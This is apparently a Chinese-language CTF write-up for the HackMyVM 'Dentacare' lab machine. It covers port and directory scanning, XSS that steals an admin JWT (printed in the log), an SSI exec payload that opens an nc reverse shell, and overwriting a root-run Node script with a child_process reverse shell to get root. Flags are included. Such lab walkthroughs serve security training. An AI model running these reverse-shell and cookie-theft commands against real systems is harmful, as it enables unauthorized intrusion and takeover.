---
date: 2025-01-18T21:14:46+08:00
title : 'HackMyVM-Dentacare'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sT -sVC -O 192.168.1.35 -p 22,80,8000 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 e7:ce:f2:f6:5d:a7:47:5a:16:2f:90:07:07:33:4e:a9 (ECDSA)
|_  256 09:db:b7:e8:ee:d4:52:b8:49:c3:cc:29:a5:6e:07:35 (ED25519)
80/tcp   open  http    Werkzeug httpd 3.0.2 (Python 3.11.2)
|_http-title: DentaCare Corporation
|_http-server-header: Werkzeug/3.0.2 Python/3.11.2
8000/tcp open  http    Apache httpd 2.4.57
|_http-server-header: Apache/2.4.57 (Debian)
|_http-title: 403 Forbidden
MAC Address: 08:00:27:26:F3:4C (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.1.35 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
/about                (Status: 200) [Size: 22975]
/blog                 (Status: 200) [Size: 23021]
/contact              (Status: 500) [Size: 27322]
/services             (Status: 200) [Size: 21296]
/admin                (Status: 302) [Size: 189] [--> /]
/comment              (Status: 405) [Size: 153]
/console              (Status: 200) [Size: 1563]
/doctors              (Status: 200) [Size: 24697]

$ curl http://192.168.1.35 2>/dev/null |grep hmv
              <a class="navbar-brand" href="index.html"><span>dentacare.hmv</span></a>
```

这里你可以把这个域名给添加到 hosts 文档里面，预防万一我们添加进去

```text
$ cat /etc/hosts
127.0.0.1       localhost
127.0.1.1       kali

# The following lines are desirable for IPv6 capable hosts
::1     localhost ip6-localhost ip6-loopback
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters

# tmp
192.168.1.35 dentacare.hmv
```

这个靶机在 http://192.168.1.35/post-comment 这个页面是有 XSS 的漏洞的

耐心等待一会就会蹦出来很多

```text
$ python -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
192.168.1.35 - - [18/Jan/2025 09:46:04] "GET /?c=Authorization=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzUxMiJ9.eyJpc3MiOiJEZW50YUNhcmUgQ29ycG9yYXRpb24gIiwiaWF0IjoxNzEyNTc0NTEyLCJleHAiOjE3NDQxMTA1MTIsImF1ZCI6ImRlbnRhY2FyZS5obXYiLCJzdWIiOiJoZWxwZGVza0BkZW50YWNhcmUuaG12IiwiR2l2ZW5OYW1lIjoiUGF0cmljayIsIlN1cm5hbWUiOiJQZXRpdCIsIkVtYWlsIjoiYWRtaW5AZGVudGFjYXJlLmhtdiIsIlJvbGUiOlsiQWRtaW5pc3RyYXRvciIsIlByb2plY3QgQWRtaW5pc3RyYXRvciJdfQ.FIMxmUCOL3a4ThN5z-7VDN8OxBK7W0krHlcVktAiZtx3KXSQsbno1q1MRUL9JMPTJeqoTr-bRL2KWyr5Kv7JnQ HTTP/1.1" 200 -
...
```

使用这个 cookie 登录一下

输入:

```text
<!--#exec cmd="mkfifo /tmp/getshell; nc 192.168.1.32 1234 0</tmp/getshell| /bin/bash 1>/tmp/getshell; rm /tmp/getshell" -->

提交前开启 nc 监听

$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.35] 37398
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

使用 pspy64 看一下进程

```text
www-data@dentacare:/tmp$ wget http://192.168.1.32/pspy64; bash pspy64
...
2025/01/18 17:09:01 CMD: UID=0     PID=238734 | /bin/sh -c /usr/bin/node /opt/appli/.config/read_comment.js
2025/01/18 17:09:03 CMD: UID=0     PID=238745 | /usr/bin/node /opt/appli/.config/read_comment.js
2025/01/18 17:09:03 CMD: UID=0     PID=238747 | /root/.cache/puppeteer/chrome/linux-123.0.6312.105/chrome-linux64/chrome --allow-pre-commit-input --disable-background-networking --disable-background-timer-throttling --disable-backgrounding-occluded-windows --disable-breakpad --disable-client-side-phishing-detection --disable-component-extensions-with-background-pages --disable-component-update --disable-default-apps --disable-dev-shm-usage --disable-extensions --disable-field-trial-config --disable-hang-monitor --disable-infobars --disable-ipc-flooding-protection --disable-popup-blocking --disable-prompt-on-repost --disable-renderer-backgrounding --disable-search-engine-choice-screen --disable-sync --enable-automation --export-tagged-pdf --generate-pdf-document-outline --force-color-profile=srgb --metrics-recording-only --no-first-run --password-store=basic --use-mock-keychain --disable-features=Translate,AcceptCHFrame,MediaRouter,OptimizationHints,ProcessPerSiteUpToMainFrameThreshold --enable-features=NetworkServiceInProcess2 --headless=new --hide-scrollbars --mute-audio about:blank --no-sandbox --disable-setuid-sandbox --remote-debugging-port=0 --user-data-dir=/tmp/puppeteer_dev_chrome_profile-E8Q0Ho
...

www-data@dentacare:/var/www/html$ ls -la /opt/appli/.config/read_comment.js
-rw-r--r-- 1 www-data www-data 1063 Apr 12  2024 /opt/appli/.config/read_comment.js
www-data@dentacare:/var/www/html$ cp /opt/appli/.config/read_comment.js /opt/appli/.config/read_comment.js.bak
```

这个地方有各种奇奇怪怪的传输bug，所以我们直接把文件传过去。

```text
$ vim getshell.js
```

写入 require('child_process').exec('nc -e /bin/bash 192.168.1.32 6666') 后保存

```text
$ python -m http.server 80
www-data@dentacare:/var/www/html$ wget http://192.168.1.32/getshell.js; cat getshell.js > /opt/appli/.config/read_comment.js

www-data@dentacare:/var/www/html$ cat /opt/appli/.config/read_comment.js
require('child_process').exec('nc -e /bin/bash 192.168.1.32 6666')

$ nc -lvnp 6666
listening on [any] 6666 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.35] 59212
id
uid=0(root) gid=0(root) groups=0(root)

root@dentacare:/home/dentist# cat user.txt
ef2f3bab2950c28547e17d32f864f172

root@dentacare:~# cat r00t.txt
31b80e67e233ed342639f36b10ecb64d
```
